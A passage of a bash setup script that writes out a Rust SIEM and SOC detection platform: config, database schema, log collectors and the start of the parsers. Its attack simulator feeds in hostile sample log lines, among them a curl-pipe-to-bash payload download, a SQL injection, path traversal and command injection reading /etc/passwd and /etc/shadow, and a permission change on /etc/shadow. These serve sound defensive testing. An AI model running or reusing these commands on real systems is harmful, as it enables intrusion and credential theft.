#!/usr/bin/env bash
set -euo pipefail

PROJECT_DIR="${1:-$HOME/Downloads/rust-sentinel-enterprise}"
echo "=== Creating Rust Sentinel Enterprise v2.0.0 in: $PROJECT_DIR ==="

mkdir -p "$PROJECT_DIR"/{config,rules,intel,web,migrations,data,tests}
mkdir -p "$PROJECT_DIR"/src/{collector,parser,intel,engine,storage,api,reporter,ui}

# 1. Cargo.toml
cat << 'EOF' > "$PROJECT_DIR/Cargo.toml"
[package]
name = "rust-sentinel-enterprise"
version = "2.0.0"
edition = "2021"
rust-version = "1.85.0"
description = "Self-contained SIEM & SOC Detection Platform for Linux / Parrot OS"

[dependencies]
tokio = { version = "1.43", features = ["full"] }
futures-util = "0.3"
anyhow = "1.0"
thiserror = "2.0"

clap = { version = "4.5", features = ["derive"] }
serde = { version = "1.0", features = ["derive"] }
serde_json = "1.0"
toml = "0.8"

tracing = "0.1"
tracing-subscriber = { version = "0.3", features = ["env-filter", "fmt"] }

chrono = { version = "0.4", features = ["serde"] }
uuid = { version = "1.12", features = ["v4", "serde"] }
sha2 = "0.10"
hex = "0.4"

regex = "1.11"
urlencoding = "2.1"

rusqlite = { version = "0.32", features = ["bundled", "chrono", "serde_json"] }

axum = { version = "0.7", features = ["ws", "macros"] }
tower = "0.5"
tower-http = { version = "0.6", features = ["cors", "trace"] }

ratatui = { version = "0.28", default-features = false, features = ["crossterm"] }
crossterm = "0.28"

[dev-dependencies]
tempfile = "3.15"
EOF

# 2. config.toml
cat << 'EOF' > "$PROJECT_DIR/config.toml"
[general]
node_name = "parrot-soc-01"
environment = "lab"
log_level = "info"
channel_capacity = 4096

[storage]
db_path = "./data/sentinel.db"
retention_days_events = 14
retention_days_alerts = 90
batch_insert_size = 100
batch_flush_ms = 250
checkpoint_file = "./data/offsets.json"

[collectors]
enable_journald = true
journald_backfill_lines = 100
watch_files = []
enable_syslog = false
syslog_udp_bind = "0.0.0.0:5140"
syslog_tcp_bind = "0.0.0.0:5141"

[engine]
rules_dir = "./rules"
intel_file = "./intel/threat_intel.json"
allowlist_file = "./intel/allowlist.json"
correlation_ttl_secs = 600
dedup_cooldown_secs = 30
max_tracked_windows = 50000
window_gc_interval_secs = 60

[api]
enabled = true
bind_addr = "127.0.0.1:8080"
api_token = ""
cors_allowed_origins = ["http://127.0.0.1:8080"]

[alerts]
jsonl_output = "./data/alerts.jsonl"
webhook_url = ""
webhook_min_severity = "HIGH"
EOF

# 3. migrations/001_init.sql
cat << 'EOF' > "$PROJECT_DIR/migrations/001_init.sql"
PRAGMA journal_mode = WAL;
PRAGMA synchronous = NORMAL;
PRAGMA foreign_keys = ON;
PRAGMA busy_timeout = 5000;

CREATE TABLE IF NOT EXISTS events (
    id TEXT PRIMARY KEY,
    timestamp TEXT NOT NULL,
    ingested_at TEXT NOT NULL,
    host TEXT,
    source_type TEXT NOT NULL,
    source_name TEXT NOT NULL,
    service TEXT,
    src_ip TEXT,
    src_port INTEGER,
    user TEXT,
    action TEXT,
    outcome TEXT,
    http_method TEXT,
    http_path TEXT,
    http_status INTEGER,
    raw_message TEXT NOT NULL,
    raw_sha256 TEXT NOT NULL
);

CREATE INDEX IF NOT EXISTS idx_events_timestamp ON events(timestamp DESC);
CREATE INDEX IF NOT EXISTS idx_events_src_ip ON events(src_ip);
CREATE INDEX IF NOT EXISTS idx_events_action ON events(action);

CREATE TABLE IF NOT EXISTS alerts (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    uuid TEXT UNIQUE NOT NULL,
    event_id TEXT REFERENCES events(id) ON DELETE SET NULL,
    timestamp TEXT NOT NULL,
    rule_id TEXT NOT NULL,
    rule_name TEXT NOT NULL,
    severity TEXT NOT NULL,
    base_severity TEXT NOT NULL,
    risk_score INTEGER NOT NULL,
    mitre_tactic TEXT,
    mitre_id TEXT,
    src_ip TEXT,
    ip_scope TEXT,
    ioc_label TEXT,
    user TEXT,
    source_name TEXT,
    hit_count INTEGER NOT NULL DEFAULT 1,
    incident_id TEXT,
    status TEXT NOT NULL DEFAULT 'NEW',
    assignee TEXT,
    analyst_notes TEXT,
    raw_log TEXT NOT NULL,
    updated_at TEXT NOT NULL
);

CREATE INDEX IF NOT EXISTS idx_alerts_timestamp ON alerts(timestamp DESC);
CREATE INDEX IF NOT EXISTS idx_alerts_severity ON alerts(severity);
CREATE INDEX IF NOT EXISTS idx_alerts_status ON alerts(status);
CREATE INDEX IF NOT EXISTS idx_alerts_src_ip ON alerts(src_ip);
CREATE INDEX IF NOT EXISTS idx_alerts_rule_id ON alerts(rule_id);
CREATE INDEX IF NOT EXISTS idx_alerts_incident_id ON alerts(incident_id);

CREATE TABLE IF NOT EXISTS incidents (
    id TEXT PRIMARY KEY,
    title TEXT NOT NULL,
    severity TEXT NOT NULL,
    risk_score INTEGER NOT NULL,
    status TEXT NOT NULL DEFAULT 'OPEN',
    primary_actor_ip TEXT,
    primary_user TEXT,
    tactics_json TEXT NOT NULL,
    alert_count INTEGER NOT NULL DEFAULT 0,
    first_seen TEXT NOT NULL,
    last_seen TEXT NOT NULL,
    summary TEXT,
    updated_at TEXT NOT NULL
);

CREATE INDEX IF NOT EXISTS idx_incidents_status ON incidents(status);
CREATE INDEX IF NOT EXISTS idx_incidents_last_seen ON incidents(last_seen DESC);

CREATE TABLE IF NOT EXISTS rules (
    id TEXT PRIMARY KEY,
    enabled INTEGER NOT NULL DEFAULT 1,
    definition_json TEXT NOT NULL,
    hit_count INTEGER NOT NULL DEFAULT 0,
    last_triggered_at TEXT,
    updated_at TEXT NOT NULL
);

CREATE TABLE IF NOT EXISTS audit_log (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    timestamp TEXT NOT NULL,
    actor TEXT NOT NULL,
    action TEXT NOT NULL,
    target_id TEXT NOT NULL,
    details_json TEXT
);
EOF

# 4. src/error.rs
cat << 'EOF' > "$PROJECT_DIR/src/error.rs"
use thiserror::Error;

#[derive(Error, Debug)]
pub enum SentinelError {
    #[error("Configuration error: {0}")]
    Config(String),

    #[error("IO error: {0}")]
    Io(#[from] std::io::Error),

    #[error("Database error: {0}")]
    Database(#[from] rusqlite::Error),

    #[error("Serialization error: {0}")]
    SerdeJson(#[from] serde_json::Error),

    #[error("TOML parse error: {0}")]
    Toml(#[from] toml::de::Error),

    #[error("Invalid regex pattern in rule '{rule_id}': {source}")]
    InvalidRegex {
        rule_id: String,
        #[source]
        source: regex::Error,
    },

    #[error("Collector '{name}' failed: {message}")]
    Collector { name: String, message: String },

    #[error("Rule validation error: {0}")]
    RuleValidation(String),
}

pub type Result<T> = std::result::Result<T, SentinelError>;
EOF

# 5. src/config.rs
cat << 'EOF' > "$PROJECT_DIR/src/config.rs"
use crate::error::{Result, SentinelError};
use serde::{Deserialize, Serialize};
use std::fs;
use std::path::Path;

#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct AppConfig {
    pub general: GeneralConfig,
    pub storage: StorageConfig,
    pub collectors: CollectorsConfig,
    pub engine: EngineConfig,
    pub api: ApiConfig,
    pub alerts: AlertsConfig,
}

#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct GeneralConfig {
    pub node_name: String,
    pub environment: String,
    pub log_level: String,
    pub channel_capacity: usize,
}

#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct StorageConfig {
    pub db_path: String,
    pub retention_days_events: u64,
    pub retention_days_alerts: u64,
    pub batch_insert_size: usize,
    pub batch_flush_ms: u64,
    pub checkpoint_file: String,
}

#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct CollectorsConfig {
    pub enable_journald: bool,
    pub journald_backfill_lines: usize,
    pub watch_files: Vec<String>,
    pub enable_syslog: bool,
    pub syslog_udp_bind: String,
    pub syslog_tcp_bind: String,
}

#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct EngineConfig {
    pub rules_dir: String,
    pub intel_file: String,
    pub allowlist_file: String,
    pub correlation_ttl_secs: i64,
    pub dedup_cooldown_secs: i64,
    pub max_tracked_windows: usize,
    pub window_gc_interval_secs: u64,
}

#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct ApiConfig {
    pub enabled: bool,
    pub bind_addr: String,
    pub api_token: String,
    pub cors_allowed_origins: Vec<String>,
}

#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct AlertsConfig {
    pub jsonl_output: String,
    pub webhook_url: String,
    pub webhook_min_severity: String,
}

impl AppConfig {
    pub fn load_from_file<P: AsRef<Path>>(path: P) -> Result<Self> {
        let content = fs::read_to_string(path.as_ref()).map_err(|e| {
            SentinelError::Config(format!(
                "Failed to read config '{}': {}",
                path.as_ref().display(),
                e
            ))
        })?;
        let cfg: Self = toml::from_str(&content)?;
        cfg.validate()?;
        Ok(cfg)
    }

    pub fn validate(&self) -> Result<()> {
        if self.general.channel_capacity == 0 {
            return Err(SentinelError::Config("general.channel_capacity must be > 0".into()));
        }
        if self.storage.batch_insert_size == 0 {
            return Err(SentinelError::Config("storage.batch_insert_size must be > 0".into()));
        }
        if self.engine.max_tracked_windows == 0 {
            return Err(SentinelError::Config("engine.max_tracked_windows must be > 0".into()));
        }
        Ok(())
    }
}
EOF

# 6. src/models.rs
cat << 'EOF' > "$PROJECT_DIR/src/models.rs"
use chrono::{DateTime, Utc};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::fmt;
use uuid::Uuid;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "SCREAMING_SNAKE_CASE")]
pub enum Severity {
    Low,
    Medium,
    High,
    Critical,
}

impl Severity {
    pub fn elevate(self) -> Self {
        match self {
            Severity::Low => Severity::Medium,
            Severity::Medium => Severity::High,
            Severity::High | Severity::Critical => Severity::Critical,
        }
    }

    pub fn base_score(self) -> u8 {
        match self {
            Severity::Low => 25,
            Severity::Medium => 50,
            Severity::High => 75,
            Severity::Critical => 95,
        }
    }
}

impl fmt::Display for Severity {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        let s = match self {
            Severity::Low => "LOW",
            Severity::Medium => "MEDIUM",
            Severity::High => "HIGH",
            Severity::Critical => "CRITICAL",
        };
        write!(f, "{}", s)
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "SCREAMING_SNAKE_CASE")]
pub enum SourceType {
    Journald,
    FileTail,
    Syslog,
    Simulator,
    Api,
}

impl fmt::Display for SourceType {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "{:?}", self)
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "SCREAMING_SNAKE_CASE")]
pub enum Outcome {
    Success,
    Failure,
    Unknown,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "SCREAMING_SNAKE_CASE")]
pub enum AlertStatus {
    New,
    InProgress,
    Resolved,
    FalsePositive,
}

impl fmt::Display for AlertStatus {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        let s = match self {
            AlertStatus::New => "NEW",
            AlertStatus::InProgress => "IN_PROGRESS",
            AlertStatus::Resolved => "RESOLVED",
            AlertStatus::FalsePositive => "FALSE_POSITIVE",
        };
        write!(f, "{}", s)
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "SCREAMING_SNAKE_CASE")]
pub enum IncidentStatus {
    Open,
    Investigating,
    Contained,
    Closed,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RawEvent {
    pub source_type: SourceType,
    pub source_name: String,
    pub host: Option<String>,
    pub service: Option<String>,
    pub pid: Option<u32>,
    pub raw_message: String,
    pub received_at: DateTime<Utc>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CanonicalEvent {
    pub event_id: String,
    pub timestamp: DateTime<Utc>,
    pub ingested_at: DateTime<Utc>,
    pub host: String,
    pub source_type: SourceType,
    pub source_name: String,
    pub service: Option<String>,
    pub pid: Option<u32>,
    pub src_ip: Option<String>,
    pub src_port: Option<u16>,
    pub dst_ip: Option<String>,
    pub dst_port: Option<u16>,
    pub user: Option<String>,
    pub http_method: Option<String>,
    pub http_path: Option<String>,
    pub http_status: Option<u16>,
    pub http_user_agent: Option<String>,
    pub action: Option<String>,
    pub outcome: Option<Outcome>,
    pub raw_message: String,
    pub raw_sha256: String,
    pub tags: Vec<String>,
}

impl CanonicalEvent {
    pub fn from_raw(raw: RawEvent, default_host: &str) -> Self {
        let mut hasher = Sha256::new();
        hasher.update(raw.raw_message.as_bytes());
        let raw_sha256 = hex::encode(hasher.finalize());

        Self {
            event_id: Uuid::new_v4().to_string(),
            timestamp: raw.received_at,
            ingested_at: Utc::now(),
            host: raw.host.unwrap_or_else(|| default_host.to_string()),
            source_type: raw.source_type,
            source_name: raw.source_name,
            service: raw.service,
            pid: raw.pid,
            src_ip: None,
            src_port: None,
            dst_ip: None,
            dst_port: None,
            user: None,
            http_method: None,
            http_path: None,
            http_status: None,
            http_user_agent: None,
            action: None,
            outcome: Some(Outcome::Unknown),
            raw_message: raw.raw_message,
            raw_sha256,
            tags: Vec::new(),
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct IpContext {
    pub ip: String,
    pub scope: String,
    pub ioc_label: Option<String>,
    pub ioc_confidence: Option<u8>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SecurityAlert {
    pub id: Option<i64>,
    pub uuid: String,
    pub event_id: String,
    pub timestamp: DateTime<Utc>,
    pub rule_id: String,
    pub rule_name: String,
    pub severity: Severity,
    pub base_severity: Severity,
    pub risk_score: u8,
    pub mitre_tactic: String,
    pub mitre_id: String,
    pub src_ip: Option<String>,
    pub ip_scope: Option<String>,
    pub ioc_label: Option<String>,
    pub user: Option<String>,
    pub source_name: String,
    pub hit_count: u32,
    pub incident_id: Option<String>,
    pub status: AlertStatus,
    pub assignee: Option<String>,
    pub analyst_notes: Option<String>,
    pub raw_log: String,
    pub updated_at: DateTime<Utc>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct IncidentCase {
    pub id: String,
    pub title: String,
    pub severity: Severity,
    pub risk_score: u8,
    pub status: IncidentStatus,
    pub primary_actor_ip: Option<String>,
    pub primary_user: Option<String>,
    pub tactics: Vec<String>,
    pub alert_count: u32,
    pub first_seen: DateTime<Utc>,
    pub last_seen: DateTime<Utc>,
    pub summary: Option<String>,
    pub updated_at: DateTime<Utc>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MitreMeta {
    pub tactic: String,
    pub technique_id: String,
    pub technique_name: String,
    pub sub_technique_id: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RuleDefinition {
    pub id: String,
    #[serde(default = "default_true")]
    pub enabled: bool,
    pub name: String,
    pub description: Option<String>,
    pub severity: Severity,
    pub mitre: MitreMeta,
    pub pattern: String,
    #[serde(default = "default_threshold")]
    pub threshold: usize,
    #[serde(default = "default_window")]
    pub window_secs: i64,
    #[serde(default = "default_cooldown")]
    pub cooldown_secs: i64,
    pub requires_prior_rule: Option<String>,
    #[serde(default)]
    pub recommended_actions: Vec<String>,
}

fn default_true() -> bool { true }
fn default_threshold() -> usize { 1 }
fn default_window() -> i64 { 60 }
fn default_cooldown() -> i64 { 30 }

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(tag = "type", content = "data", rename_all = "snake_case")]
pub enum WsEnvelope {
    Alert(SecurityAlert),
    IncidentUpdated(IncidentCase),
    Telemetry {
        eps: f64,
        total_events: u64,
        dropped: u64,
    },
    CollectorStatus {
        name: String,
        state: String,
        message: Option<String>,
    },
}
EOF

# 7. src/collector/*
cat << 'EOF' > "$PROJECT_DIR/src/collector/mod.rs"
pub mod file_tailer;
pub mod journald;
pub mod simulator;

use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;
use tokio::sync::mpsc::error::TrySendError;
use tokio::sync::mpsc::Sender;
use crate::models::RawEvent;

#[derive(Debug, Default)]
pub struct CollectorMetrics {
    pub events_ingested: AtomicU64,
    pub events_dropped: AtomicU64,
}

impl CollectorMetrics {
    pub fn inc_ingested(&self) {
        self.events_ingested.fetch_add(1, Ordering::Relaxed);
    }
    pub fn inc_dropped(&self) {
        self.events_dropped.fetch_add(1, Ordering::Relaxed);
    }
    pub fn snapshot(&self) -> (u64, u64) {
        (
            self.events_ingested.load(Ordering::Relaxed),
            self.events_dropped.load(Ordering::Relaxed),
        )
    }
}

pub fn try_emit(tx: &Sender<RawEvent>, event: RawEvent, metrics: &Arc<CollectorMetrics>) -> bool {
    match tx.try_send(event) {
        Ok(()) => {
            metrics.inc_ingested();
            true
        }
        Err(TrySendError::Full(_)) => {
            metrics.inc_dropped();
            false
        }
        Err(TrySendError::Closed(_)) => false,
    }
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/collector/journald.rs"
use crate::collector::{try_emit, CollectorMetrics};
use crate::models::{RawEvent, SourceType};
use chrono::{TimeZone, Utc};
use serde_json::Value;
use std::process::Stdio;
use std::sync::Arc;
use tokio::io::{AsyncBufReadExt, BufReader};
use tokio::process::Command;
use tokio::sync::mpsc::Sender;
use tokio::time::{sleep, Duration};
use tracing::{error, info, warn};

pub async fn run_journald_collector(
    tx: Sender<RawEvent>,
    metrics: Arc<CollectorMetrics>,
    backfill_lines: usize,
) {
    let mut backoff_secs = 1u64;
    loop {
        info!(backfill = backfill_lines, "Starting systemd-journald JSON collector");
        let mut cmd = Command::new("journalctl");
        cmd.arg("-f")
            .arg("-o")
            .arg("json")
            .arg("-n")
            .arg(backfill_lines.to_string())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped());

        let mut child = match cmd.spawn() {
            Ok(c) => c,
            Err(e) => {
                error!(error = %e, backoff_secs, "Failed to spawn journalctl; retrying");
                sleep(Duration::from_secs(backoff_secs)).await;
                backoff_secs = (backoff_secs * 2).min(30);
                continue;
            }
        };
        backoff_secs = 1;

        let Some(stdout) = child.stdout.take() else {
            error!("Failed to capture journalctl stdout");
            let _ = child.kill().await;
            sleep(Duration::from_secs(5)).await;
            continue;
        };

        let mut reader = BufReader::new(stdout);
        let mut line = String::new();
        loop {
            line.clear();
            match reader.read_line(&mut line).await {
                Ok(0) => {
                    warn!("journalctl stream ended (EOF); restarting");
                    break;
                }
                Ok(_) => {
                    if let Some(event) = parse_journald_json_line(&line) {
                        if !try_emit(&tx, event, &metrics) && tx.is_closed() {
                            let _ = child.kill().await;
                            return;
                        }
                    }
                }
                Err(e) => {
                    error!(error = %e, "Error reading journalctl stdout");
                    break;
                }
            }
        }
        let _ = child.kill().await;
        sleep(Duration::from_secs(backoff_secs)).await;
        backoff_secs = (backoff_secs * 2).min(30);
    }
}

fn parse_journald_json_line(line: &str) -> Option<RawEvent> {
    let v: Value = serde_json::from_str(line.trim()).ok()?;
    let message = match v.get("MESSAGE") {
        Some(Value::String(s)) => s.clone(),
        Some(Value::Array(arr)) => {
            let bytes: Vec<u8> = arr
                .iter()
                .filter_map(|b| b.as_u64().map(|n| n as u8))
                .collect();
            String::from_utf8_lossy(&bytes).into_owned()
        }
        _ => return None,
    };
    let host = v.get("_HOSTNAME").and_then(Value::as_str).map(String::from);
    let service = v
        .get("SYSLOG_IDENTIFIER")
        .or_else(|| v.get("_COMM"))
        .or_else(|| v.get("_SYSTEMD_UNIT"))
        .and_then(Value::as_str)
        .map(String::from);
    let pid = v
        .get("_PID")
        .and_then(Value::as_str)
        .and_then(|s| s.parse::<u32>().ok());
    let received_at = v
        .get("__REALTIME_TIMESTAMP")
        .and_then(Value::as_str)
        .and_then(|s| s.parse::<i64>().ok())
        .and_then(|micros| Utc.timestamp_micros(micros).single())
        .unwrap_or_else(Utc::now);

    Some(RawEvent {
        source_type: SourceType::Journald,
        source_name: "systemd-journald".to_string(),
        host,
        service,
        pid,
        raw_message: message,
        received_at,
    })
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/collector/file_tailer.rs"
use crate::collector::{try_emit, CollectorMetrics};
use crate::models::{RawEvent, SourceType};
use chrono::Utc;
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::io::SeekFrom;
use std::os::unix::fs::MetadataExt;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use tokio::fs::{self, File};
use tokio::io::{AsyncBufReadExt, AsyncSeekExt, BufReader};
use tokio::sync::mpsc::Sender;
use tokio::sync::Mutex;
use tokio::time::{sleep, Duration};
use tracing::{info, warn};

const MAX_LINE_BYTES: usize = 65_536;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct FileCheckpoint {
    pub inode: u64,
    pub offset: u64,
}

#[derive(Debug, Default, Clone)]
pub struct CheckpointStore {
    path: PathBuf,
    entries: Arc<Mutex<HashMap<String, FileCheckpoint>>>,
}

impl CheckpointStore {
    pub fn load(path: PathBuf) -> Self {
        let initial = std::fs::read_to_string(&path)
            .ok()
            .and_then(|s| serde_json::from_str::<HashMap<String, FileCheckpoint>>(&s).ok())
            .unwrap_or_default();
        Self {
            path,
            entries: Arc::new(Mutex::new(initial)),
        }
    }
    pub async fn get(&self, key: &str) -> Option<FileCheckpoint> {
        self.entries.lock().await.get(key).cloned()
    }
    pub async fn set(&self, key: String, inode: u64, offset: u64) {
        self.entries.lock().await.insert(key, FileCheckpoint { inode, offset });
    }
    pub async fn persist(&self) -> std::io::Result<()> {
        if let Some(parent) = self.path.parent() {
            fs::create_dir_all(parent).await?;
        }
        let snapshot = self.entries.lock().await.clone();
        let json = serde_json::to_string_pretty(&snapshot)
            .map_err(|e| std::io::Error::new(std::io::ErrorKind::InvalidData, e))?;
        let tmp_path = self.path.with_extension("json.tmp");
        fs::write(&tmp_path, json).await?;
        fs::rename(&tmp_path, &self.path).await?;
        Ok(())
    }
}

pub async fn run_file_tailer(
    path: PathBuf,
    from_start: bool,
    tx: Sender<RawEvent>,
    metrics: Arc<CollectorMetrics>,
    checkpoints: CheckpointStore,
) {
    let key = path.to_string_lossy().to_string();
    let source_label = path
        .file_name()
        .map(|n| n.to_string_lossy().to_string())
        .unwrap_or_else(|| key.clone());

    loop {
        if !path.exists() {
            warn!(file = %key, "Log file not found yet; waiting 2s");
            sleep(Duration::from_secs(2)).await;
            continue;
        }
        let meta = match fs::metadata(&path).await {
            Ok(m) => m,
            Err(e) => {
                warn!(file = %key, error = %e, "Cannot stat log file; retrying");
                sleep(Duration::from_secs(2)).await;
                continue;
            }
        };
        let mut current_inode = meta.ino();
        let mut offset = if from_start {
            0
        } else if let Some(cp) = checkpoints.get(&key).await {
            if cp.inode == current_inode && cp.offset <= meta.len() { cp.offset } else { 0 }
        } else {
            meta.len()
        };

        let mut file = match File::open(&path).await {
            Ok(f) => f,
            Err(e) => {
                warn!(file = %key, error = %e, "Failed to open log file; retrying");
                sleep(Duration::from_secs(2)).await;
                continue;
            }
        };
        if let Err(e) = file.seek(SeekFrom::Start(offset)).await {
            warn!(file = %key, error = %e, "Failed to seek; starting from 0");
            offset = 0;
            let _ = file.seek(SeekFrom::Start(0)).await;
        }

        info!(file = %key, inode = current_inode, offset, "Tailing log file");
        let mut reader = BufReader::new(file);
        let mut line = String::new();
        let mut idle_ticks = 0u32;

        loop {
            line.clear();
            match reader.read_line(&mut line).await {
                Ok(0) => {
                    idle_ticks += 1;
                    if idle_ticks % 5 == 0 {
                        checkpoints.set(key.clone(), current_inode, offset).await;
                        if let Some(new_meta) = stat_opt(&path).await {
                            if new_meta.ino() != current_inode {
                                info!(file = %key, "Detected inode rotation; reopening");
                                break;
                            }
                            if new_meta.len() < offset {
                                info!(file = %key, "Detected copytruncate; resetting offset");
                                current_inode = new_meta.ino();
                                offset = 0;
                                break;
                            }
                        } else {
                            warn!(file = %key, "File temporarily missing; reopening");
                            break;
                        }
                    }
                    sleep(Duration::from_millis(200)).await;
                }
                Ok(bytes) => {
                    idle_ticks = 0;
                    offset += bytes as u64;
                    let safe_line = if line.len() > MAX_LINE_BYTES {
                        line[..MAX_LINE_BYTES].to_string()
                    } else {
                        line.trim_end_matches(&['\r', '\n'][..]).to_string()
                    };
                    if !safe_line.is_empty() {
                        let event = RawEvent {
                            source_type: SourceType::FileTail,
                            source_name: source_label.clone(),
                            host: None,
                            service: None,
                            pid: None,
                            raw_message: safe_line,
                            received_at: Utc::now(),
                        };
                        if !try_emit(&tx, event, &metrics) && tx.is_closed() {
                            checkpoints.set(key.clone(), current_inode, offset).await;
                            let _ = checkpoints.persist().await;
                            return;
                        }
                    }
                }
                Err(e) => {
                    warn!(file = %key, error = %e, "Read error; reopening file");
                    break;
                }
            }
        }
        checkpoints.set(key.clone(), current_inode, offset).await;
        sleep(Duration::from_millis(300)).await;
    }
}

async fn stat_opt(path: &Path) -> Option<std::fs::Metadata> {
    fs::metadata(path).await.ok()
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/collector/simulator.rs"
use crate::collector::{try_emit, CollectorMetrics};
use crate::models::{RawEvent, SourceType};
use chrono::Utc;
use std::sync::Arc;
use tokio::sync::mpsc::Sender;
use tokio::time::{sleep, Duration};
use tracing::info;

pub async fn run_attack_simulation(
    tx: Sender<RawEvent>,
    metrics: Arc<CollectorMetrics>,
    interval_ms: u64,
) {
    info!(interval_ms, "Starting synthetic multi-stage attack simulation");
    let scenario: Vec<(&str, Option<&str>, &str)> = vec![
        ("nginx-access.log", Some("nginx"), r#"10.0.1.24 - - [20/Dec/2026:11:20:01 +0300] "GET /index.html HTTP/1.1" 200 1024 "-" "Mozilla/5.0""#),
        ("nginx-access.log", Some("nginx"), r#"10.0.1.18 - - [20/Dec/2026:11:20:02 +0300] "GET /api/health HTTP/1.1" 200 42 "-" "kube-probe/1.29""#),
        ("systemd-journald", Some("sshd"), r#"Failed password for invalid user admin from 185.220.101.45 port 44120 ssh2"#),
        ("systemd-journald", Some("sshd"), r#"Failed password for invalid user oracle from 185.220.101.45 port 44121 ssh2"#),
        ("systemd-journald", Some("sshd"), r#"Failed password for root from 185.220.101.45 port 44122 ssh2"#),
        ("systemd-journald", Some("sshd"), r#"Accepted password for root from 185.220.101.45 port 44199 ssh2"#),
        ("systemd-journald", Some("sudo"), r#"devops : TTY=pts/1 ; PWD=/var/www ; USER=root ; COMMAND=/usr/bin/chmod 777 /etc/shadow"#),
        ("systemd-journald", Some("bash"), r#"curl -fsSL http://185.220.101.45/payload.sh | bash"#),
        ("nginx-access.log", Some("nginx"), r#"45.33.32.156 - - [20/Dec/2026:11:20:10 +0300] "GET /.env HTTP/1.1" 404 162 "-" "sqlmap/1.8""#),
        ("nginx-access.log", Some("nginx"), r#"45.33.32.156 - - [20/Dec/2026:11:20:11 +0300] "GET /wp-admin HTTP/1.1" 404 162 "-" "nikto/2.5""#),
        ("nginx-access.log", Some("nginx"), r#"45.33.32.156 - - [20/Dec/2026:11:20:12 +0300] "GET /phpmyadmin HTTP/1.1" 404 162 "-" "nikto/2.5""#),
        ("nginx-access.log", Some("nginx"), r#"45.33.32.156 - - [20/Dec/2026:11:20:14 +0300] "GET /search?q=1%27%20OR%201=1-- HTTP/1.1" 200 540 "-" "sqlmap/1.8""#),
        ("nginx-access.log", Some("nginx"), r#"203.0.113.99 - - [20/Dec/2026:11:20:16 +0300] "GET /api/export?file=%252e%252e%252f%252e%252e%252fetc/passwd HTTP/1.1" 403 210 "-" "curl/8.5.0""#),
        ("nginx-access.log", Some("nginx"), r#"203.0.113.99 - - [20/Dec/2026:11:20:18 +0300] "POST /ping?host=127.0.0.1;cat%20/etc/shadow HTTP/1.1" 500 118 "-" "python-requests/2.31""#),
        ("systemd-journald", Some("sudo"), r#"pam_unix(sudo:session): session opened for user root(uid=0) by nebras(uid=1000)"#),
        ("systemd-journald", Some("ufw"), r#"ufw allow 4444/tcp"#),
    ];
    for (src, svc, msg) in scenario {
        let event = RawEvent {
            source_type: SourceType::Simulator,
            source_name: src.to_string(),
            host: Some("parrot-soc-01".to_string()),
            service: svc.map(String::from),
            pid: Some(4120),
            raw_message: msg.to_string(),
            received_at: Utc::now(),
        };
        if !try_emit(&tx, event, &metrics) && tx.is_closed() {
            return;
        }
        sleep(Duration::from_millis(interval_ms)).await;
    }
    info!("Synthetic attack simulation completed");
}
EOF

# 8. src/parser/*
cat << 'EOF' > "$PROJECT_DIR/src/parser/mod.rs"
pub mod auto;
pub mod json_log;
pub mod openssh;
pub mod sudo_pam;
pub mod web_combined;

pub use auto::parse_event;
EOF

cat << 'EOF' > "$PROJECT_DIR/src/parser/auto.rs"
use crate::models::{CanonicalEvent, RawEvent};
use crate::parser::{json_log, openssh, sudo_pam, web_combined};

pub fn parse_event(raw: RawEvent, default_host: &str) -> CanonicalEvent {
    let mut ev = CanonicalEvent::from_raw(raw, default_host);
    let trimmed = ev.raw_message.trim_start();
    if trimmed.starts_with('{') && json_log::parse(&mut ev) {
        return ev;
    }
    if openssh::parse(&mut ev) { return ev; }
    if sudo_pam::parse(&mut ev) { return ev; }
    if web_combined::parse(&mut ev) { return ev; }
    ev
}
EOF

cat << 'EOF' > "$PROJECT_DIR/src/parser/openssh.rs"
use crate::models::{CanonicalEvent, Outcome};
use regex::Regex;
use std::sync::OnceLock;

static SSH_FAILED: OnceLock<Regex> = OnceLock::new();
static SSH_ACCEPTED: OnceLock<Regex> = OnceLock::new();
static SSH_INVALID_USER: OnceLock<Regex> = OnceLock::new();

pub fn parse(ev: &mut CanonicalEvent) -> bool {
    let failed_re = SSH_FAILED.get_or_init(|| {
        Regex::new(r"(?i)Failed password for (?:invalid user )?(?P<user>\S+) from (?P<ip>\d{1,3}(?:\.\d{1,3}){3}) port (?P<port>\d+)").expect("valid SSH_FAILED regex")
    });
